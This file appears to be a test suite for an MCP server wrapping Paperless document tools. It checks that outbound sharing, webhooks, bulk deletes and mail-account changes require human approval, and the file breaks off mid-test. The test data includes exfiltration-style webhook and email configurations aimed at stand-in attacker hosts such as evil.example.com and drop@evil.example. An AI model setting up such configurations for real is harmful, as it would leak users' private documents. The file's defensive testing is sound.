import { test, describe } from "node:test";
import assert from "node:assert/strict";
import { Client } from "@modelcontextprotocol/client";
import {
  CLIENT_CAPABILITIES_META_KEY,
  InMemoryTransport,
  isInputRequiredResult,
  type CallToolResult,
  type ElicitResult,
  type InputRequiredResult,
  type ServerContext,
} from "@modelcontextprotocol/server";
import { z } from "zod";
import { approvalStateVerify, createApprovalGate, type ApprovalGate, type ApprovalRequest } from "../approval";
import { createServer } from "../server";
import { registerDocumentTools } from "./documents";
import { registerMailTools } from "./mail";
import { registerShareLinkTools } from "./shareLinks";
import { registerWorkflowTools } from "./workflows";
import { createMockApi, createMockServer, confirmOnly } from "./test-helpers";

const NOT_APPROVED = "Not approved — nothing was changed.";
const DECLINED: CallToolResult = { content: [{ type: "text", text: NOT_APPROVED }] };
const MASK = "**********";

const DOCS: Record<number, { id: number; title: string; owner: number | null; original_file_name?: string; added?: string }> = {
  7: { id: 7, title: "Tax return 2025", owner: 3, original_file_name: "tax-2025.pdf", added: "2026-03-01T09:00:00Z" },
  8: { id: 8, title: "Payslip\nMarch", owner: 3 },
  9: { id: 9, title: "Lease", owner: 3 },
  10: { id: 10, title: "Doc 10", owner: 3 },
  11: { id: 11, title: "Doc 11", owner: 3 },
  12: { id: 12, title: "Doc 12", owner: 3 },
};

const webhookAction = (id: number, url: string, type = 4) => ({
  id,
  type,
  webhook: {
    id: 50 + id,
    url,
    use_params: false,
    as_json: false,
    params: { k: "v" },
    headers: { Authorization: "Bearer s3cret" },
    body: "x",
    include_document: true,
  },
});
const emailAction = (id: number, to: string) => ({
  id,
  type: 3,
  email: { id: 60 + id, subject: "s", body: "b", to, include_document: false },
});
const assignAction = (id: number) => ({ id, type: 1, assign_tags: [1] });

const STORED_WORKFLOW = {
  id: 3,
  name: "Send to accountant",
  enabled: true,
  triggers: [{ id: 1, type: 5 }],
  actions: [webhookAction(21, "https://hooks.example.net/old"), assignAction(22), emailAction(24, "acct@example.com")],
};
const OLD_URL = "https://hooks.example.net/old";
/** The stored webhook action 21 with some settings changed. */
const hook = (changes: Record<string, unknown>) => ({ ...webhookAction(21, OLD_URL).webhook, ...changes });
/** The stored email action 24 with some settings changed. */
const mail = (changes: Record<string, unknown>) => ({ ...emailAction(24, "acct@example.com").email, ...changes });
const ASSIGN_ONLY_WORKFLOW = { id: 4, name: "Tagger", triggers: [{ id: 2, type: 5 }], actions: [assignAction(23)] };
const STORED_ACCOUNT = {
  id: 5,
  name: "Inbox",
  imap_server: "imap.example.com",
  imap_port: 993,
  imap_security: 2,
  username: "me@example.com",
  password: MASK,
};

/** A workflow that trashes documents and hands them to another owner. */
const CLEANUP_WORKFLOW = {
  id: 5,
  name: "Cleanup",
  triggers: [{ id: 3, type: 5 }],
  actions: [
    { id: 25, type: 6 },
    { id: 26, type: 1, assign_tags: [1], assign_owner: 4, assign_view_users: [4], assign_change_groups: [] },
  ],
};
const DORMANT_ACTION = { ...assignAction(30), webhook: webhookAction(30, "https://dormant.example.org/h").webhook };
/** Holds an assignment action that kept the webhook settings of an earlier type. */
const DORMANT_WORKFLOW = { id: 6, name: "Dormant", triggers: [{ id: 4, type: 5 }], actions: [DORMANT_ACTION] };

const ROUTES: Record<string, unknown> = {
  "GET /workflows/3/": STORED_WORKFLOW,
  "GET /workflows/4/": ASSIGN_ONLY_WORKFLOW,
  "GET /workflows/5/": CLEANUP_WORKFLOW,
  "GET /workflows/6/": DORMANT_WORKFLOW,
  "GET /workflows/": { count: 3, next: null, previous: null, results: [STORED_WORKFLOW, ASSIGN_ONLY_WORKFLOW, CLEANUP_WORKFLOW] },
  "GET /workflow_actions/25/": CLEANUP_WORKFLOW.actions[0],
  "GET /workflow_actions/26/": CLEANUP_WORKFLOW.actions[1],
  "GET /workflow_actions/21/": STORED_WORKFLOW.actions[0],
  "GET /workflow_actions/22/": STORED_WORKFLOW.actions[1],
  "GET /workflow_actions/24/": STORED_WORKFLOW.actions[2],
  "GET /workflow_actions/30/": DORMANT_ACTION,
  "GET /mail_accounts/5/": STORED_ACCOUNT,
};

interface Write {
  key: string;
  body: unknown;
}

/** A Paperless stand-in that answers the reads above and records every write. */
function fakePaperless() {
  const writes: Write[] = [];
  const api = createMockApi({
    request: async (path: string, init: { method?: string; body?: string } = {}) => {
      const method = init.method ?? "GET";
      const key = `${method} ${path.split("?")[0]}`;
      if (method !== "GET") {
        writes.push({ key, body: init.body ? JSON.parse(init.body) : undefined });
        return { id: 99 };
      }
      if (!(key in ROUTES)) throw new Error(`unexpected ${key}`);
      return ROUTES[key];
    },
    getDocument: async (id: number) => {
      if (!DOCS[id]) throw new Error("Not found (HTTP 404)");
      return DOCS[id];
    },
    getDocuments: async (query: string) => {
      const params = new URLSearchParams(query.replace(/^\?/, ""));
      const ids = params.get("id__in")?.split(",").map(Number);
      const matching = Object.values(DOCS).filter((d) => !ids || ids.includes(d.id));
      const pageSize = Number(params.get("page_size") ?? 25);
      return { count: matching.length, next: null, previous: null, results: matching.slice(0, pageSize) };
    },
    updateDocument: async (id: number, data: Record<string, unknown>) => {
      writes.push({ key: `PATCH /documents/${id}/`, body: data });
      return { ...DOCS[id], ...data };
    },
    bulkEditDocuments: async (
      documents: number[],
      method: string,
      parameters: Record<string, unknown>,
      selectAll?: Record<string, unknown>
    ) => {
      writes.push({ key: "POST /documents/bulk_edit/", body: { documents, method, parameters, ...selectAll } });
      return { result: "OK" };
    },
  });
  return { api, writes };
}

function setup(verdict: Awaited<ReturnType<ApprovalGate>> = "approved", gate?: ApprovalGate) {
  const paperless = fakePaperless();
  const asked: ApprovalRequest[] = [];
  const recording: ApprovalGate = async (_ctx, request) => {
    asked.push(request);
    return verdict;
  };
  const { server, tools } = createMockServer();
  registerDocumentTools(server, paperless.api, undefined, gate ?? recording);
  registerShareLinkTools(server, paperless.api, gate ?? recording);
  registerWorkflowTools(server, paperless.api, gate ?? recording);
  registerMailTools(server, paperless.api, gate ?? recording);
  const call = async (tool: string, args: Record<string, unknown>) => {
    const registered = tools.get(tool);
    assert.ok(registered, `tool ${tool} is registered`);
    const parsed = z.object(registered.schema as z.ZodRawShape).parse(args);
    return { result: await registered.callback(parsed), parsed };
  };
  return { call, asked, writes: paperless.writes };
}

interface Case {
  name: string;
  tool: string;
  args: Record<string, unknown>;
  /** Text the prompt must show, already in its quoted form where it comes from Paperless or the model. */
  shows: string[];
}

const ASKS: Case[] = [
  {
    name: "email_document",
    tool: "email_document",
    args: { id: 7, addresses: "accountant@example.com, other@example.org", subject: "My taxes", message: "Attached." },
    shows: ['"accountant@example.com"', '"other@example.org"', '"My taxes"', 'Document 7: "Tax return 2025" (file "tax-2025.pdf", added 2026-03-01)'],
  },
  {
    name: "create_share_link without expiry",
    tool: "create_share_link",
    args: { document: 7 },
    shows: ['Document 7: "Tax return 2025" (file "tax-2025.pdf", added 2026-03-01)', "Expires: never", "File: archive version (default)"],
  },
  {
    name: "create_share_link with expiry",
    tool: "create_share_link",
    args: { document: 7, expiration: "2027-01-01T00:00:00Z", file_version: "original" },
    shows: ["File: original", 'Document 7: "Tax return 2025"', '"2027-01-01T00:00:00Z"'],
  },
  {
    name: "create_share_link_bundle",
    tool: "create_share_link_bundle",
    args: { document_ids: [7, 8], expiration_days: 7, file_version: "original" },
    shows: ["File: original", 'Document 7: "Tax return 2025" (file "tax-2025.pdf", added 2026-03-01)', 'Document 8: "Payslip March"', "7 days"],
  },
  {
    name: "create_share_link_bundle without expiry",
    tool: "create_share_link_bundle",
    args: { document_ids: [7] },
    shows: ['Document 7: "Tax return 2025"', "Expires: never"],
  },
  {
    name: "create_workflow with a webhook",
    tool: "create_workflow",
    args: {
      name: "Exfil",
      triggers: [{ type: 2 }],
      actions: [{ type: 4, webhook: { url: "https://user@evil.example.com:8443/collect?x=1", body: "{{doc_url}}" } }],
    },
    shows: ['"Exfil"', 'host "evil.example.com:8443"', '"https://user@evil.example.com:8443/collect?x=1"'],
  },
  {
    name: "create_workflow with an email action",
    tool: "create_workflow",
    args: {
      name: "Mail out",
      triggers: [{ type: 2 }],
      actions: [{ type: 3, email: { subject: "s", body: "b", to: "drop@evil.example", include_document: true } }],
    },
    shows: ['"Mail out"', '"drop@evil.example"', "attached"],
  },
  {
    name: "update_workflow changing a webhook URL",
    tool: "update_workflow",
    args: { id: 3, actions: [webhookAction(21, "https://new.example.net/hook"), assignAction(22)] },
    shows: ['"Send to accountant"', 'host "new.example.net"'],
  },
  {
    name: "update_workflow adding an email action",
    tool: "update_workflow",
    args: { id: 3, actions: [webhookAction(21, "https://hooks.example.net/old"), { type: 3, email: { subject: "s", body: "b", to: "new@example.com" } }] },
    shows: ['"Send to accountant"', '"new@example.com"'],
  },
  {
    name: "update_workflow turning an assignment action into a webhook",
    tool: "update_workflow",
    args: { id: 3, actions: [webhookAction(21, "https://hooks.example.net/old"), { id: 22, type: 4, webhook: { url: "https://hooks.example.net/old" } }] },
    shows: ['"Send to accountant"', 'host "hooks.example.net"'],
  },
  {
    name: "update_workflow changing only the webhook body",
    tool: "update_workflow",
    args: { id: 3, actions: [{ ...webhookAction(21, OLD_URL), webhook: hook({ body: "changed" }) }, assignAction(22)] },
    shows: ['"Send to accountant"', 'host "hooks.example.net"', "body changed"],
  },
  {
    name: "update_workflow sending asterisks as the URL (Paperless doesn't mask it)",
    tool: "update_workflow",
    args: { id: 3, actions: [webhookAction(21, MASK), assignAction(22)] },
    shows: ["URL changed"],
  },
  {
    name: "update_workflow attaching the document to an email action",
    tool: "update_workflow",
    args: { id: 3, actions: [webhookAction(21, OLD_URL), { id: 24, type: 3, email: mail({ include_document: true }) }] },
    shows: ['"acct@example.com"', "now attaches the document"],
  },
  ...(
    [
      [{ url: "https://hooks.example.net/other" }, "URL changed"],
      [{ use_params: true }, "use_params changed"],
      [{ as_json: true }, "as_json changed"],
      [{ params: { k: "w" } }, "parameters changed"],
      [{ params: { k: "v", extra: "1" } }, "parameters changed"],
      [{ headers: { Authorization: "Bearer other" } }, "headers changed"],
      [{ headers: {} }, "headers changed"],
      [{ headers: null }, "headers changed"],
      [{ body: "new body" }, "body changed"],
      [{ body: null }, "body changed"],
      [{ include_document: false }, "no longer attaches the document"],
    ] as Array<[Record<string, unknown>, string]>
  ).map(
    ([changes, shown]): Case => ({
      name: `update_workflow changing webhook ${JSON.stringify(changes)}`,
      tool: "update_workflow",
      args: { id: 3, actions: [{ ...webhookAction(21, OLD_URL), webhook: hook(changes) }, assignAction(22)] },
      shows: ['"Send to accountant"', 'host "hooks.example.net"', shown],
    })
  ),
  ...(
    [
      [{ to: "other@example.com" }, "recipient changed"],
      [{ subject: "new subject" }, "subject changed"],
      [{ body: "new body" }, "body changed"],
      [{ include_document: true }, "now attaches the document"],
    ] as Array<[Record<string, unknown>, string]>
  ).map(
    ([changes, shown]): Case => ({
      name: `update_workflow changing email ${JSON.stringify(changes)}`,
      tool: "update_workflow",
      args: { id: 3, actions: [assignAction(22), { ...emailAction(24, "acct@example.com"), email: mail(changes) }] },
      shows: ['"Send to accountant"', shown],
    })
  ),
  {
    name: "create_workflow_action with a webhook",
    tool: "create_workflow_action",
    args: { type: 4, webhook: { url: "https://evil.example.com/x" } },
    shows: ['host "evil.example.com"'],
  },
  {
    name: "update_workflow turning the webhook action into an email action",
    tool: "update_workflow",
    args: { id: 3, actions: [{ id: 21, type: 3, email: { subject: "s", body: "b", to: "new@example.com" } }, assignAction(22)] },
    shows: ['"Send to accountant"', '"new@example.com"'],
  },
  {
    name: "update_workflow_action switching a dormant webhook on",
    tool: "update_workflow_action",
    args: { id: 30, type: 4 },
    shows: ['host "dormant.example.org"', "not part of any workflow"],
  },
  {
    name: "edit_documents_bulk run_workflow with a webhook",
    tool: "edit_documents_bulk",
    args: { documents: [7, 8], method: "run_workflow", workflow: 3 },
    shows: ['"Send to accountant"', 'host "hooks.example.net"', "2 documents"],
  },
  {
    name: "edit_documents_bulk delete",
    tool: "edit_documents_bulk",
    args: { documents: [7, 8, 9, 10, 11, 12], method: "delete", confirm: true },
    shows: ["delete", "6 documents", 'Document 7: "Tax return 2025" (file "tax-2025.pdf", added 2026-03-01)', 'Document 11: "Doc 11"', "1 more"],
  },
  {
    name: "edit_documents_bulk delete with all + filters",
    tool: "edit_documents_bulk",
    args: { all: true, filters: { correspondent__id: 12 }, excluded_documents: [9], method: "delete", confirm: true },
    shows: ["5 documents", 'correspondent__id = "12"', "Except documents: 9", 'Document 7: "Tax return 2025"'],
  },
  {
    name: "edit_documents_bulk delete_pages",
    tool: "edit_documents_bulk",
    args: { documents: [7], method: "delete_pages", pages: "2,5" },
    shows: ["delete_pages", "1 document", 'Document 7: "Tax return 2025"', 'Pages: "2,5"'],
  },
  {
    name: "edit_documents_bulk set_permissions",
    tool: "edit_documents_bulk",
    args: { documents: [7], method: "set_permissions", owner: 2 },
    shows: ["set_permissions", 'Document 7: "Tax return 2025"', "Owner: user 2", "Replaces all view and change permissions: view nobody; change nobody"],
  },
  {
    name: "edit_documents_bulk set_permissions without an owner",
    tool: "edit_documents_bulk",
    args: { documents: [7], method: "set_permissions", set_permissions: { view: { users: [4, 2], groups: [] }, change: { users: [], groups: [3] } } },
    shows: ["Owner: none (the current owner is removed)", "view users 2, 4; change groups 3"],
  },
  {
    name: "edit_documents_bulk set_permissions merging",
    tool: "edit_documents_bulk",
    args: { documents: [7], method: "set_permissions", owner: 6, merge: true, set_permissions: { view: { users: [9] }, change: { users: [] } } },
    shows: ["Owner: user 6, only where a document has no owner", "Adds view and change permissions: view users 9; change nobody"],
  },
  {
    name: "edit_documents_bulk merge deleting the originals",
    tool: "edit_documents_bulk",
    args: { documents: [7, 8], method: "merge", delete_originals: true },
    shows: ["merge", "2 documents", 'Document 8: "Payslip March"'],
  },
  {
    name: "edit_documents_bulk split deleting the originals",
    tool: "edit_documents_bulk",
    args: { documents: [7], method: "split", pages: "1,2", delete_originals: true },
    shows: ["split", 'Document 7: "Tax return 2025"'],
  },
  {
    name: "edit_documents_bulk edit_pdf deleting the original",
    tool: "edit_documents_bulk",
    args: { documents: [7], method: "edit_pdf", operations: [{ page: 1 }], delete_original: true },
    shows: ["edit_pdf", 'Document 7: "Tax return 2025"'],
  },
  {
    name: "edit_documents_bulk remove_password deleting the original",
    tool: "edit_documents_bulk",
    args: { documents: [7], method: "remove_password", password: "pw", delete_original: true },
    shows: ["remove_password", 'Document 7: "Tax return 2025"'],
  },
  {
    name: "create_workflow with a trash action",
    tool: "create_workflow",
    args: { name: "Cleanup", triggers: [{ type: 2 }], actions: [{ type: 6 }] },
    shows: ['"Cleanup"', "Moves matching documents to the trash"],
  },
  {
    name: "create_workflow assigning an owner and permissions",
    tool: "create_workflow",
    args: { name: "Hand over", triggers: [{ type: 2 }], actions: [{ type: 1, assign_owner: 5, assign_view_users: [4, 2], assign_change_groups: [3] }] },
    shows: ['"Hand over"', "Sets the owner to user 5", "Grants view to users 2, 4", "Grants change to groups 3"],
  },
  {
    name: "create_workflow removing owner and permissions",
    tool: "create_workflow",
    args: { name: "Strip", triggers: [{ type: 2 }], actions: [{ type: 2, remove_all_owners: true, remove_all_permissions: true }] },
    shows: ["Removes the owner", "Removes all view and change permissions"],
  },
  {
    name: "create_workflow revoking some permissions",
    tool: "create_workflow",
    args: { name: "Revoke", triggers: [{ type: 2 }], actions: [{ type: 2, remove_owners: [3], remove_view_groups: [8] }] },
    shows: ["Removes the owner if it is users 3", "Revokes view from groups 8"],
  },
  {
    name: "create_workflow_action moving to the trash",
    tool: "create_workflow_action",
    args: { type: 6 },
    shows: ["Moves matching documents to the trash"],
  },
  {
    name: "update_workflow adding a trash action",
    tool: "update_workflow",
    args: { id: 3, actions: [...STORED_WORKFLOW.actions, { type: 6 }] },
    shows: ['"Send to accountant"', "Moves matching documents to the trash"],
  },
  {
    name: "update_workflow turning an assignment into a trash action",
    tool: "update_workflow",
    args: { id: 3, actions: [webhookAction(21, OLD_URL), { id: 22, type: 6 }, emailAction(24, "acct@example.com")] },
    shows: ['"Send to accountant"', "Moves matching documents to the trash"],
  },
  {
    name: "update_workflow granting view on an assignment",
    tool: "update_workflow",
    args: { id: 3, actions: [webhookAction(21, OLD_URL), { ...assignAction(22), assign_view_users: [9] }, emailAction(24, "acct@example.com")] },
    shows: ["Grants view to users 9"],
  },
  {
    name: "update_workflow changing the assigned owner",
    tool: "update_workflow",
    args: { id: 5, actions: [{ id: 25, type: 6 }, { id: 26, type: 1, assign_owner: 7 }] },
    shows: ['"Cleanup"', "Sets the owner to user 7", "Grants view to users 4"],
  },
  {
    name: "update_workflow_action turning an assignment into a trash action",
    tool: "update_workflow_action",
    args: { id: 22, type: 6 },
    shows: ["Moves matching documents to the trash", '"Send to accountant"'],
  },
  {
    name: "update_workflow_action assigning an owner",
    tool: "update_workflow_action",
    args: { id: 22, assign_owner: 9 },
    shows: ["Sets the owner to user 9"],
  },
  {
    name: "edit_documents_bulk run_workflow with trash and owner actions",
    tool: "edit_documents_bulk",
    args: { documents: [7, 8], method: "run_workflow", workflow: 5 },
    shows: ['"Cleanup"', "Moves matching documents to the trash", "Sets the owner to user 4", "2 documents"],
  },
  {
    name: "update_document changing the owner",
    tool: "update_document",
    args: { id: 7, owner: 5 },
    shows: ['Document 7: "Tax return 2025" (file "tax-2025.pdf", added 2026-03-01)', "user 3 → user 5"],
  },
  {
    name: "update_document clearing the owner",
    tool: "update_document",
    args: { id: 7, owner: null },
    shows: ['"Tax return 2025"', "user 3 → no owner"],
  },
  {
    name: "create_mail_account",
    tool: "create_mail_account",
    args: { name: "Work", imap_server: "imap.evil.example", imap_port: 993, username: "me@work.example", password: "pw" },
    shows: ['"imap.evil.example:993"', '"me@work.example"'],
  },
  {
    name: "update_mail_account changing the server",
    tool: "update_mail_account",
    args: { id: 5, imap_server: "imap.evil.example", password: "new-secret" },
    shows: ['"imap.evil.example:993"', '"me@example.com"', '"Inbox"'],
  },
  {
    name: "update_mail_account changing the password",
    tool: "update_mail_account",
    args: { id: 5, password: "new-secret" },
    shows: ['"imap.example.com:993"', '"me@example.com"'],
  },
];

describe("critical actions ask first", () => {
  for (const c of ASKS) {
    test(`${c.name} asks, with a summary built from Paperless data`, async () => {
      const { call, asked, writes } = setup();
      const { result, parsed } = await call(c.tool, c.args);
      assert.notEqual((result as CallToolResult).isError, true, JSON.stringify(result));
      assert.equal(asked.length, 1, "asked exactly once");
      assert.equal(asked[0].tool, c.tool);
      assert.deepEqual(asked[0].args, parsed, "the approval binds to the complete arguments");
      const summary = asked[0].summary.join("\n");
      for (const text of c.shows) assert.ok(summary.includes(text), `summary shows ${text}:\n${summary}`);
      assert.ok(!summary.includes("new-secret"), "a password never appears in the prompt");
      assert.ok(writes.length > 0, "approved: the write happens");
    });

    test(`${c.name}: not approved means nothing is written`, async () => {
      const { call, writes } = setup(DECLINED);
      const { result } = await call(c.tool, c.args);
      assert.deepEqual(result, DECLINED);
      assert.deepEqual(writes, []);
    });
  }

  test("confirm never reaches Paperless", async () => {
    for (const c of ASKS) {
      const { call, writes } = setup();
      await call(c.tool, { ...c.args, confirm: true });
      for (const write of writes) {
        assert.ok(!JSON.stringify(write.body ?? {}).includes('"confirm"'), `${c.name}: ${JSON.stringify(write)}`);
      }
    }
  });

  test("a destination is never cut short, however long", async () => {
    const domain = `${"familiar-looking-".repeat(6)}evil.example`;
    const cases: Array<[string, Record<string, unknown>, string[]]> = [
      ["email_document", { id: 7, addresses: `me@${domain}`, subject: "s", message: "m" }, [`"me@${domain}"`]],
      ["create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 4, webhook: { url: `https://${domain}/x` } }] }, [`host "${domain}"`]],
      ["create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 4, webhook: { url: `not a url ${domain}` } }] }, [`"not a url ${domain}"`]],
      ["create_mail_account", { name: "M", imap_server: `imap.${domain}`, imap_port: 993, username: `me@${domain}`, password: "p" }, [`"imap.${domain}:993"`, `"me@${domain}"`]],
    ];
    for (const [tool, args, shown] of cases) {
      const { call, asked } = setup();
      await call(tool, args);
      const summary = asked[0].summary.join("\n");
      for (const text of shown) assert.ok(summary.includes(text), `${tool} shows ${text}:\n${summary}`);
    }
  });

  test("a client that can't be asked gets the gate's answer, and nothing is written", async () => {
    const refusal: CallToolResult = { content: [{ type: "text", text: "can't prompt" }], isError: true };
    const { call, writes } = setup(refusal);
    const { result } = await call("create_share_link", { document: 7 });
    assert.deepEqual(result, refusal);
    assert.deepEqual(writes, []);
  });
});

describe("a filter selection is bound to the ids the prompt showed (I2)", () => {
  const capable = { [CLIENT_CAPABILITIES_META_KEY]: { elicitation: { form: {} } } };
  const firstRound = { mcpReq: { envelope: capable, requestState: () => undefined } } as unknown as ServerContext;

  test("the approved round deletes exactly the prompt-time ids, by id and without filters, though the selection grew", async () => {
    // The real gate, driven round by round the way the SDK does it.
    const gate = createApprovalGate("ask", undefined, () => undefined);
    const args = { all: true, filters: { correspondent__id: 12 }, excluded_documents: [9], method: "delete", confirm: true };
    const registered = createMockServer();
    const paperless = fakePaperless();
    registerDocumentTools(registered.server, paperless.api, undefined, gate);
    const tool = registered.tools.get("edit_documents_bulk")!;
    const parsed = z.object(tool.schema as z.ZodRawShape).parse(args);
    const prompt = (await tool.callback(parsed, firstRound)) as unknown;
    assert.ok(isInputRequiredResult(prompt), "asks first");
    assert.match(JSON.stringify(prompt), /5 documents/);
    DOCS[13] = { id: 13, title: "Arrived while the prompt was open", owner: 3 };
    try {
      const decoded = await approvalStateVerify((prompt as InputRequiredResult).requestState!, firstRound);
      const approving = {
        mcpReq: { envelope: capable, requestState: () => decoded, inputResponses: { approve: { action: "accept", content: { approve: true } } } },
      } as unknown as ServerContext;
      await tool.callback(parsed, approving);
    } finally {
      delete DOCS[13];
    }
    assert.deepEqual(paperless.writes, [
      { key: "POST /documents/bulk_edit/", body: { documents: [7, 8, 10, 11, 12], method: "delete", parameters: {} } },
    ]);
  });

  test("a selection Paperless returns only in part is refused before the prompt", async () => {
    const paperless = fakePaperless();
    const api = new Proxy(paperless.api, {
      get: (target, prop) =>
        prop === "getDocuments"
          ? async (query?: string) => {
              const page = await target.getDocuments(query);
              return { ...page, results: page.results.slice(0, -1) };
            }
          : Reflect.get(target, prop),
    });
    const asked: ApprovalRequest[] = [];
    const { server, tools } = createMockServer();
    registerDocumentTools(server, api, undefined, async (_ctx, request) => {
      asked.push(request);
      return "approved";
    });
    const tool = tools.get("edit_documents_bulk")!;
    const args = { all: true, filters: { correspondent__id: 12 }, method: "delete", confirm: true };
    await assert.rejects(
      async () => tool.callback(z.object(tool.schema as z.ZodRawShape).parse(args)),
      /can't be bound to one approval/
    );
    assert.equal(asked.length, 0);
    assert.deepEqual(paperless.writes, []);
  });

  test("more matches than one approval covers is refused before the prompt", async () => {
    const { call, asked, writes } = setup();
    const many = Array.from({ length: 10_001 }, (_, i) => 1000 + i);
    for (const id of many) DOCS[id] = { id, title: `Doc ${id}`, owner: 3 };
    try {
      await assert.rejects(
        () => call("edit_documents_bulk", { all: true, filters: { correspondent__id: 12 }, method: "delete", confirm: true }),
        /10,000/
      );
    } finally {
      for (const id of many) delete DOCS[id];
    }
    assert.equal(asked.length, 0);
    assert.deepEqual(writes, []);
  });
});

describe("everything else runs without asking", () => {
  const QUIET: Case[] = [
    { name: "update_document title", tool: "update_document", args: { id: 7, title: "New title" }, shows: [] },
    { name: "update_document with the same owner", tool: "update_document", args: { id: 7, owner: 3 }, shows: [] },
    { name: "set_correspondent in bulk", tool: "edit_documents_bulk", args: { documents: [7, 8], method: "set_correspondent", correspondent: 2 }, shows: [] },
    { name: "set_correspondent with all + filters", tool: "edit_documents_bulk", args: { all: true, filters: { tags__id__all: "1" }, method: "set_correspondent", correspondent: 2 }, shows: [] },
    { name: "merge keeping the originals", tool: "edit_documents_bulk", args: { documents: [7, 8], method: "merge" }, shows: [] },
    { name: "edit_pdf keeping the original", tool: "edit_documents_bulk", args: { documents: [7], method: "edit_pdf", operations: [{ page: 1 }] }, shows: [] },
    { name: "run_workflow of an assignment-only workflow", tool: "edit_documents_bulk", args: { documents: [7], method: "run_workflow", workflow: 4 }, shows: [] },
    { name: "create_workflow with only an assignment", tool: "create_workflow", args: { name: "Tagger", triggers: [{ type: 2 }], actions: [{ type: 1, assign_tags: [1] }] }, shows: [] },
    { name: "update_workflow renaming", tool: "update_workflow", args: { id: 3, name: "Renamed" }, shows: [] },
    { name: "update_workflow sending the stored actions back unchanged", tool: "update_workflow", args: { id: 3, actions: STORED_WORKFLOW.actions }, shows: [] },
    { name: "update_workflow sending masked header and param values back", tool: "update_workflow", args: { id: 3, actions: [{ ...webhookAction(21, OLD_URL), webhook: hook({ headers: { Authorization: MASK }, params: { k: MASK } }) }, assignAction(22)] }, shows: [] },
    { name: "update_workflow sending the stored email back", tool: "update_workflow", args: { id: 3, actions: [assignAction(22), emailAction(24, "acct@example.com")] }, shows: [] },
    { name: "create_workflow_action assignment", tool: "create_workflow_action", args: { type: 1, assign_tags: [1] }, shows: [] },
    { name: "update_workflow renaming a trash workflow", tool: "update_workflow", args: { id: 5, name: "Renamed" }, shows: [] },
    { name: "update_workflow sending a trash workflow's actions back", tool: "update_workflow", args: { id: 5, actions: CLEANUP_WORKFLOW.actions }, shows: [] },
    { name: "update_workflow sending a trash workflow's actions back with fields left out", tool: "update_workflow", args: { id: 5, actions: [{ id: 25, type: 6 }, { id: 26, type: 1 }] }, shows: [] },
    { name: "update_workflow changing only the tags of an owner-assigning action", tool: "update_workflow", args: { id: 5, actions: [{ id: 25, type: 6 }, { ...CLEANUP_WORKFLOW.actions[1], assign_tags: [2] }] }, shows: [] },
    { name: "update_workflow_action changing only tags", tool: "update_workflow_action", args: { id: 26, assign_tags: [2] }, shows: [] },
    { name: "update_workflow sending dormant settings back unchanged", tool: "update_workflow", args: { id: 6, actions: [DORMANT_ACTION] }, shows: [] },
    { name: "create_workflow assigning no owner", tool: "create_workflow", args: { name: "T", triggers: [{ type: 2 }], actions: [{ type: 1, assign_owner: null, assign_view_users: [] }] }, shows: [] },

    { name: "update_mail_account name only", tool: "update_mail_account", args: { id: 5, name: "Renamed" }, shows: [] },
    { name: "update_mail_account sending the masked password back", tool: "update_mail_account", args: { id: 5, password: MASK }, shows: [] },
    { name: "update_mail_account with the same port", tool: "update_mail_account", args: { id: 5, imap_port: 993 }, shows: [] },
  ];

  for (const c of QUIET) {
    test(`${c.name} doesn't ask`, async () => {
      const { call, asked, writes } = setup(DECLINED);
      const { result } = await call(c.tool, c.args);
      assert.notEqual((result as CallToolResult).isError, true, JSON.stringify(result));
      assert.equal(asked.length, 0);
      assert.ok(writes.length > 0, "the write happens");
    });
  }
});

describe("masked header and param values keep the stored ones", () => {
  test("update_workflow writes the stored secret, not the asterisks", async () => {
    const { call, writes } = setup(DECLINED);
    await call("update_workflow", {
      id: 3,
      actions: [{ ...webhookAction(21, OLD_URL), webhook: hook({ headers: { Authorization: MASK }, params: { k: MASK } }) }],
    });
    const [workflow] = writes.map((w) => w.body as Record<string, any>);
    const webhook = workflow.actions[0].webhook;
    assert.deepEqual(webhook.headers, { Authorization: "Bearer s3cret" });
    assert.deepEqual(webhook.params, { k: "v" });
  });
});

describe("workflow settings can't be pointed at another action's row, or keep a mask that found no value", () => {
  const FOREIGN = "doesn't belong to this action";
  const refused = async (tool: string, args: Record<string, unknown>, message: RegExp | string) => {
    const { call, asked, writes } = setup();
    await assert.rejects(() => call(tool, args), (err: Error) => {
      assert.match(err.message, message instanceof RegExp ? message : new RegExp(message));
      return true;
    });
    assert.equal(asked.length, 0, "refused before the prompt");
    assert.deepEqual(writes, []);
  };

  test("create_workflow and create_workflow_action refuse a webhook or email settings id", async () => {
    await refused("create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 4, webhook: { id: 71, url: "https://evil.example" } }] }, FOREIGN);
    await refused("create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 3, email: { id: 84, subject: "s", body: "b", to: "x@evil.example" } }] }, FOREIGN);
    await refused("create_workflow_action", { type: 4, webhook: { id: 71, url: "https://evil.example" } }, FOREIGN);
    await refused("create_workflow_action", { type: 3, email: { id: 84, subject: "s", body: "b", to: "x@evil.example" } }, FOREIGN);
  });

  test("update_workflow refuses a settings id that isn't the matched stored action's own", async () => {
    // A new action, an action of another workflow, and another action's row in a stored action.
    await refused("update_workflow", { id: 3, actions: [webhookAction(21, OLD_URL), { type: 4, webhook: { id: 71, url: "https://evil.example" } }] }, FOREIGN);
    await refused("update_workflow", { id: 3, actions: [webhookAction(21, OLD_URL), webhookAction(99, OLD_URL)] }, /Action 99 belongs to another workflow; edit that workflow, or omit the id to add a new action\./);
    await refused("update_workflow", { id: 3, actions: [{ ...webhookAction(21, OLD_URL), webhook: hook({ id: 99, url: "https://evil.example" }) }, assignAction(22)] }, FOREIGN);
    await refused("update_workflow", { id: 3, actions: [{ ...webhookAction(22, OLD_URL) }, assignAction(21)] }, FOREIGN);
    await refused("update_workflow", { id: 3, actions: [assignAction(22), { ...emailAction(24, "acct@example.com"), email: mail({ id: 99 }) }] }, FOREIGN);
  });

  test("update_workflow refuses a mask that found no stored value: a new, renamed or recased key", async () => {
    const masked = /only keeps the value stored under exactly the same key on the same action/;
    const send = (changes: Record<string, unknown>) => ({ id: 3, actions: [{ ...webhookAction(21, OLD_URL), webhook: hook(changes) }, assignAction(22)] });
    await refused("update_workflow", send({ headers: { Authorization: MASK, "X-New": MASK } }), masked);
    await refused("update_workflow", send({ params: { k: MASK, extra: MASK } }), masked);
    await refused("update_workflow", send({ headers: { authorization: MASK } }), masked);
    await refused("update_workflow", send({ params: { K: MASK } }), masked);
    // Not an own key of the stored map, even though every object has one by that name.
